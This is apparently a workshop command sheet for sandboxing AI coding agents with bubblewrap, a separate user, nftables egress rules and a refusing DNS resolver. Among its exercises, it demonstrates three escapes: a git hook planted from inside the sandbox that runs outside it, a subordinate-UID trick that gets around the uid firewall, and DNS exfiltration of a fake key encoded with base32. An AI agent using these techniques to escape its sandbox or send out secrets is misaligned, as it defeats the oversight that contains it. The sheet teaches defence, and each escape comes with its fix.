# Workshop commands

Every command of the workshop slides, in the order of the modules. Copy them from here.
Do not type them from the screen.

- `host$` blocks run on the host, outside the bottle.
- `bottle$` blocks run in the shell that the line before them opens.
- The lab is `~/embottle/lab`. Keep it there: the bottle mounts an empty `/tmp`, so a lab
  under `/tmp` gives wrong results.
- Use a VM if you can. Module 2 runs the probe without a bottle, and module 5 loads
  firewall rules.

## Setup check

```bash
uname -r                          # Linux 6.2 or later
cat /sys/kernel/security/lsm      # "landlock" must be in the list
python3 --version                 # 3.11 or later
bwrap --version
sudo nft --version                # nft is in /usr/sbin, sudo finds it
dig -v; tcpdump --version; curl --version
podman --version                  # optional
embottle --help
```

## Module 2: baseline

```bash
~/embottle/workshop/make-lab.sh
cd ~/embottle/lab
embottle run                      # choose your agent's box command, or the demo sandbox
mv "$(ls -t embottle-*.json | head -1)" before.json
```

## Module 3: filesystem

The first bottle, by hand. It opens a shell in the bottle:

```bash
cd ~/embottle/lab
bwrap --ro-bind / / \
    --dev /dev --proc /proc --tmpfs /tmp \
    --bind "$PWD" "$PWD" \
    --unshare-pid --die-with-parent \
    -- bash
```

The same bottle as the box command:

```bash
embottle run --workspace . -- bwrap --ro-bind / / \
    --dev /dev --proc /proc --tmpfs /tmp \
    --bind "$PWD" "$PWD" \
    --unshare-pid --die-with-parent --
```

Hands-on: plant a git hook from inside the bottle.

```bash
# host$ open the bottle with the bwrap command above, then:
# bottle$
printf '#!/bin/sh\necho escaped > /tmp/escaped\n' > .git/hooks/pre-commit
chmod +x .git/hooks/pre-commit
exit
```

```bash
# host$ the hook runs outside the bottle
git -c user.name=lab -c user.email=lab@example.invalid \
    commit --allow-empty --no-gpg-sign -m test
cat /tmp/escaped                  # prints: escaped
rm .git/hooks/pre-commit /tmp/escaped
```

Block it. `bottle.sh` has the full command (read-only trap paths, hidden secret
directories). Try the same hook again:

```bash
~/embottle/workshop/bottle.sh --step 3 -- bash
# bottle$
printf '#!/bin/sh\necho escaped > /tmp/escaped\n' > .git/hooks/pre-commit
# bash: .git/hooks/pre-commit: Read-only file system
exit
```

```bash
BOTTLE_PRINT=1 ~/embottle/workshop/bottle.sh --step 3 -- bash   # show the bwrap arguments
embottle run --workspace . -- ~/embottle/workshop/bottle.sh --step 3 --
```

## Module 4: user and sockets

A separate user for the agent:

```bash
sudo useradd --create-home agent
sudo passwd --lock agent
id agent                          # no sudo, docker or wheel group
grep '^agent:' /etc/subuid /etc/subgid   # module 5 needs these lines
sudo -u agent ls ~                # must fail. If not: chmod o-rx ~
```

Sockets: run the probe with an empty `/run` and runtime directory, and no ssh-agent:

```bash
cd ~/embottle/lab
embottle run --workspace . -- ~/embottle/workshop/bottle.sh --step 4 --
```

## Module 5: egress and DNS

### Filter by user ID, and its gap

The proxy address is `127.0.0.1` here. Every other address is rejected, also your DNS
resolver.

```bash
PROXY=127.0.0.1
sudo nft -f - <<EOF
table inet agent {
  chain out {
    type filter hook output priority 0; policy accept;
    meta skuid "agent" ip daddr != $PROXY reject
    meta skuid "agent" meta nfproto ipv6 reject
  }
}
EOF
# the agent's own uid: 000
sudo -u agent curl -so /dev/null -w '%{http_code}\n' --max-time 5 https://example.org
# a subordinate uid: 200
sudo -u agent unshare --user --map-auto --setuid 1 --setgid 1 \
    curl -so /dev/null -w '%{http_code}\n' --max-time 5 https://example.org
sudo nft delete table inet agent
```

`000` means blocked, `200` means open. Own `000` and subordinate `200`: the subordinate
user ID goes around the filter.

### Filter by cgroup

As your own user. You need a systemd user session (a normal desktop or ssh login).

```bash
PROXY=127.0.0.1
systemd-run --user --quiet --scope --slice=agent.slice -- sleep 3600 &
holder=$!
for _ in $(seq 25); do grep -q '/agent.slice/' "/proc/$holder/cgroup" && break; sleep 0.2; done
slice=$(sed -n 's|^0::/||p' "/proc/$holder/cgroup")
slice=${slice%%/agent.slice/*}/agent.slice
level=$(tr '/' '\n' <<<"$slice" | grep -c .)
echo "slice: $slice  level: $level"
sudo nft -f - <<EOF
table inet agent {
  chain out {
    type filter hook output priority 0; policy accept;
    socket cgroupv2 level $level "$slice" ip daddr != $PROXY reject
    socket cgroupv2 level $level "$slice" meta nfproto ipv6 reject
  }
}
EOF
# in the slice: 000
systemd-run --user --quiet --scope --slice=agent.slice -- \
    curl -so /dev/null -w '%{http_code}\n' --max-time 5 https://example.org
# a subordinate uid in the slice: 000 too. This is the fix
systemd-run --user --quiet --scope --slice=agent.slice -- \
    unshare --user --map-auto --setuid 1 --setgid 1 \
    curl -so /dev/null -w '%{http_code}\n' --max-time 5 https://example.org
# outside the slice: 200
curl -so /dev/null -w '%{http_code}\n' --max-time 5 https://example.org
sudo nft delete table inet agent
kill "$holder"
```

The `sleep 3600` process keeps the slice alive. When the last process in the slice stops,
the slice goes away, and the rule matches nothing.

The whole module with a control for each check, as one script:

```bash
~/embottle/workshop/flow-test/egress-vm.sh
```

### DNS leak

Two terminals.

```bash
# host$ terminal 1
sudo tcpdump -nli any port 53 | grep leak
```

```bash
# host$ terminal 2: bottle step 4 still has the network
cd ~/embottle/lab
~/embottle/workshop/bottle.sh --step 4 -- bash
# bottle$
dig $(base32 -w0 < fake.key | tr -d =).leak.example
exit
```

Terminal 1 shows the fake key as a subdomain. The fix: a resolver outside the bottle that
refuses names that are not on the list. unbound, in the `server:` section:

```
local-zone: "." refuse
local-zone: "pypi.org." transparent
```

## Module 6: secrets

```bash
cd ~/embottle/lab
bash -c 'source .env && export' | grep WORKSHOP    # the export leak: the fake token
~/embottle/workshop/bottle.sh --step 6 -- env      # the empty environment
embottle run --workspace . -- ~/embottle/workshop/bottle.sh --step 6 --
```

The proxy that adds the real token outside the bottle (needs mitmproxy):

```bash
INJECT_TOKEN=<real token> INJECT_HOSTS=api.example.com \
    mitmdump -s ~/embottle/workshop/inject.py
```

## Module 7: outside the bottle

```bash
embottle inventory
```

## Module 8: rerun and compare

```bash
cd ~/embottle/lab
embottle run --workspace . -- ~/embottle/workshop/bottle.sh --step 6 --   # or your bottle
mv "$(ls -t embottle-*.json | head -1)" after.json
embottle compare before.json after.json
```

## Clean up

```bash
sudo nft delete table inet agent 2>/dev/null
sudo userdel --remove agent
chmod -R u+w ~/embottle/lab && rm -r ~/embottle/lab   # git objects are read-only
```
